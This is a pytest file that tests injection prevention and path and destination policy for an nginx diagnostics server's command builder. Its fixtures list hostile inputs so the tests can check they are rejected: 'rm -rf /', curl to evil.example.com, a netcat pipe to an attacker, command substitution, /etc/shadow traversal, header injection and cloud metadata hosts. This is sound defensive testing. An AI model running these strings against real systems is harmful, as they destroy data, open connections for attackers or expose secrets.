"""Command composition, injection prevention, path and destination policy.

These test ``ops.build_command``, which is the whole command surface of the
server. Nothing here needs SSH — that is the point of separating composition
from execution.
"""

from __future__ import annotations

import re
import shlex

import pytest

from app.core.errors import ErrorCode, NginxMcpError, PolicyError
from app.inventory import build_inventory, validate_hostname
from app.services import ops
from tests.conftest import document

# Anything that could terminate an argument or start a new command.
DANGEROUS = [
    "; rm -rf /",
    "&& curl http://evil.example.com",
    "| nc attacker 1234",
    "`id`",
    "$(id)",
    "\nid",
    "' ; id ; '",
    '" ; id ; "',
    "../../etc/shadow",
    "/etc/shadow",
]


def dispatcher_server():
    return build_inventory(document(ssh={"mode": "dispatcher"})).get("lab-nginx")


# ---------------------------------------------------------------------------
# Identifier-shaped inputs never reach a command
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("payload", DANGEROUS)
def test_malicious_log_id_is_rejected(server, payload):
    """A log_id is looked up in the inventory; it never becomes command text."""
    with pytest.raises(PolicyError, match="not approved"):
        ops.build_command(server, "tail_log", log_id=payload)


@pytest.mark.parametrize("payload", DANGEROUS)
def test_malicious_upstream_id_is_rejected(server, payload):
    with pytest.raises(PolicyError, match="not approved"):
        ops.build_command(server, "probe_dns", upstream_id=payload)


@pytest.mark.parametrize("payload", DANGEROUS)
def test_malicious_cert_path_is_rejected(server, payload):
    with pytest.raises((PolicyError, NginxMcpError)):
        ops.build_command(server, "cert_info", path=payload)


@pytest.mark.parametrize("payload", DANGEROUS + ["2024-01-01; id", "yesterday`id`"])
def test_malicious_since_is_rejected(server, payload):
    with pytest.raises(NginxMcpError) as excinfo:
        ops.build_command(server, "journal", log_id="unit", since=payload)
    assert excinfo.value.code is ErrorCode.INVALID_INPUT


@pytest.mark.parametrize("since", ["1 hour ago", "2024-01-01", "2024-01-01 12:30",
                                   "2024-01-01 12:30:45", "today", "yesterday", "30 minutes ago"])
def test_valid_since_values_accepted(server, since):
    assert "journalctl" in ops.build_command(server, "journal", log_id="unit", since=since) \
        or "nginx-diag" in ops.build_command(server, "journal", log_id="unit", since=since)


def test_unknown_operation_is_unsupported(server):
    with pytest.raises(NginxMcpError) as excinfo:
        ops.build_command(server, "rm_minus_rf")
    assert excinfo.value.code is ErrorCode.UNSUPPORTED


# ---------------------------------------------------------------------------
# Composed commands are safe by construction
# ---------------------------------------------------------------------------

def test_every_no_arg_op_composes(server):
    for name in ("capabilities", "nginx_version", "nginx_dump_config",
                 "nginx_test_config", "service_status", "process_list",
                 "listening_sockets"):
        assert ops.build_command(server, name)


def test_log_path_appears_quoted_and_bounded(server):
    command = ops.build_command(server, "tail_log", log_id="access",
                                max_lines=25, max_bytes=4096)
    tokens = shlex.split(command)
    assert "/var/log/nginx/access.log" in tokens
    assert "25" in tokens and "4096" in tokens


def test_line_and_byte_limits_are_clamped_not_trusted(server):
    command = ops.build_command(server, "tail_log", log_id="access",
                                max_lines=10 ** 9, max_bytes=10 ** 12)
    tokens = shlex.split(command)
    assert str(server.limits.max_log_lines) in tokens
    assert str(server.limits.max_log_bytes) in tokens


def test_negative_limits_clamped_up(server):
    tokens = shlex.split(
        ops.build_command(server, "tail_log", log_id="access", max_lines=-5, max_bytes=-5)
    )
    assert "1" in tokens  # max_lines floor
    assert "1024" in tokens  # max_bytes floor


def test_privileged_op_routes_through_the_wrapper(server):
    command = ops.build_command(server, "nginx_dump_config")
    assert command.startswith("sudo -n /usr/local/sbin/nginx-diag nginx_dump_config")
    assert " sh -c" not in command


def test_unprivileged_op_does_not_use_sudo(server):
    assert "sudo" not in ops.build_command(server, "process_list")


def test_dispatcher_mode_sends_only_op_and_args():
    """In dispatcher mode no shell text crosses the wire at all."""
    server = dispatcher_server()
    command = ops.build_command(server, "tail_log", log_id="access", max_lines=10)
    assert shlex.split(command)[0] == "tail_log"
    assert "sh -c" not in command
    assert "sudo" not in command


def test_dispatcher_mode_probe_carries_only_validated_values():
    server = dispatcher_server()
    tokens = shlex.split(
        ops.build_command(server, "probe_tcp", upstream_id="app", port=8080, timeout=3)
    )
    assert tokens == ["probe_tcp", "10.0.2.10", "8080", "3"]


# ---------------------------------------------------------------------------
# Path restrictions
# ---------------------------------------------------------------------------

def test_certificate_outside_approved_root_rejected(server):
    with pytest.raises(PolicyError, match="outside the approved roots"):
        ops.build_command(server, "cert_info", path="/opt/other/cert.pem")


def test_certificate_inside_approved_root_accepted(server):
    command = ops.build_command(server, "cert_info", path="/etc/nginx/ssl/site.pem")
    assert "/etc/nginx/ssl/site.pem" in command


@pytest.mark.parametrize(
    "key_path",
    [
        "/etc/nginx/ssl/site.key",
        "/etc/nginx/ssl/privkey.pem",
        "/etc/nginx/ssl/private/site.pem",
        "/etc/nginx/ssl/site.p12",
        "/etc/nginx/ssl/id_rsa",
        "/etc/nginx/.htpasswd",
    ],
)
def test_private_key_material_never_read(server, key_path):
    with pytest.raises(PolicyError, match="private key|authentication material"):
        ops.build_command(server, "cert_info", path=key_path)


def test_without_certificate_roots_only_the_config_root_is_readable():
    """config_roots always exist, so they are the fallback approval set."""
    server = build_inventory(document(certificate_roots=[])).get("lab-nginx")
    assert ops.build_command(server, "cert_info", path="/etc/nginx/ssl/site.pem")
    with pytest.raises(PolicyError, match="outside the approved roots"):
        ops.build_command(server, "cert_info", path="/etc/letsencrypt/live/x/fullchain.pem")


def test_resolve_path_is_restricted_to_the_same_roots(server):
    with pytest.raises(PolicyError):
        ops.build_command(server, "resolve_path", path="/root/.ssh/id_rsa")


# ---------------------------------------------------------------------------
# Destination policy
# ---------------------------------------------------------------------------

def test_unapproved_port_rejected(server):
    with pytest.raises(PolicyError, match="not approved"):
        ops.build_command(server, "probe_tcp", upstream_id="app", port=22)


def test_approved_port_accepted(server):
    assert "8443" in ops.build_command(server, "probe_tcp", upstream_id="app", port=8443)


def test_http_probe_refused_when_not_enabled(server):
    with pytest.raises(PolicyError, match="not enabled"):
        ops.build_command(server, "probe_http", upstream_id="app", port=8080, path="/")


def test_http_probe_refused_for_unapproved_path(server):
    with pytest.raises(PolicyError, match="not in the approved"):
        ops.build_command(server, "probe_http", upstream_id="api", port=443, path="/admin")


def test_http_probe_accepted_for_approved_path(server):
    command = ops.build_command(server, "probe_http", upstream_id="api", port=443,
                                path="/healthz", scheme="https")
    assert "https://api.internal.example.com:443/healthz" in command
    assert "GET" in shlex.split(command)


@pytest.mark.parametrize("bad_path", ["../admin", "//evil", "/x\r\nHost: evil", "/x y", "no-slash"])
def test_http_path_validation(server, bad_path):
    with pytest.raises(PolicyError):
        ops.build_command(server, "probe_http", upstream_id="api", port=443, path=bad_path)


@pytest.mark.parametrize("host", ["169.254.169.254", "metadata.google.internal", "instance-data"])
def test_validate_hostname_refuses_metadata(host):
    with pytest.raises(PolicyError, match="metadata endpoint"):
        validate_hostname(host)


@pytest.mark.parametrize("host", ["ok.example.com", "10.0.0.1", "2001:db8::1", "a-b.c-d.example"])
def test_validate_hostname_accepts_normal_hosts(host):
    assert validate_hostname(host)


@pytest.mark.parametrize(
    "host", ["bad host", "-leading.example.com", "a" * 300, "x;y.com", "", "evil.com/path"]
)
def test_validate_hostname_rejects_malformed(host):
    with pytest.raises(PolicyError):
        validate_hostname(host)


def test_discovered_destination_still_needs_approval(server):
    from app.services import probe

    with pytest.raises(PolicyError, match="Discovery in a config is not approval"):
        probe.resolve_configured_destination(server, "leaked.example.com", 443)


def test_discovered_destination_maps_to_approved_entry(server):
    from app.services import probe

    upstream = probe.resolve_configured_destination(server, "10.0.2.10", 8080)
    assert upstream.id == "app"


def test_discovered_destination_wrong_port_rejected(server):
    from app.services import probe

    with pytest.raises(PolicyError, match="port 9999 is not approved"):
        probe.resolve_configured_destination(server, "10.0.2.10", 9999)


# ---------------------------------------------------------------------------
# Structural guarantee: nothing mutating exists in the table
# ---------------------------------------------------------------------------

MUTATING = re.compile(
    r"(?i)\b(reload|restart|start|stop|kill|signal|chmod|chown|chgrp|rm|mv|cp|tee|dd|"
    r"apt|yum|dnf|apk|pip|install|systemctl\s+(start|stop|restart|reload|enable|disable)|"
    r"nginx\s+-s)\b"
)


def test_no_operation_can_mutate(server):
    """Every composed command, for every op, is free of mutating verbs."""
    samples = {
        "capabilities": {}, "nginx_version": {}, "nginx_dump_config": {},
        "nginx_test_config": {}, "service_status": {}, "process_list": {},
        "listening_sockets": {},
        "tail_log": {"log_id": "access"},
        "journal": {"log_id": "unit"},
        "resolve_path": {"path": "/etc/nginx/ssl/site.pem"},
        "cert_info": {"path": "/etc/nginx/ssl/site.pem"},
        "cert_chain": {"path": "/etc/nginx/ssl/site.pem"},
        "probe_dns": {"upstream_id": "app"},
        "probe_tcp": {"upstream_id": "app"},
        "probe_tls": {"upstream_id": "app"},
        "probe_http": {"upstream_id": "api", "path": "/healthz"},
    }
    assert set(samples) == set(ops.OPS), "every operation must be covered by this test"
    for name, params in samples.items():
        command = ops.build_command(server, name, **params)
        assert not MUTATING.search(command), f"{name} composed a mutating command: {command}"


def test_ops_table_has_no_shell_or_editor_operation():
    forbidden = {"shell", "exec", "run", "sh", "bash", "write", "upload", "edit",
                 "reload", "restart", "sudo"}
    assert not (forbidden & set(ops.OPS))
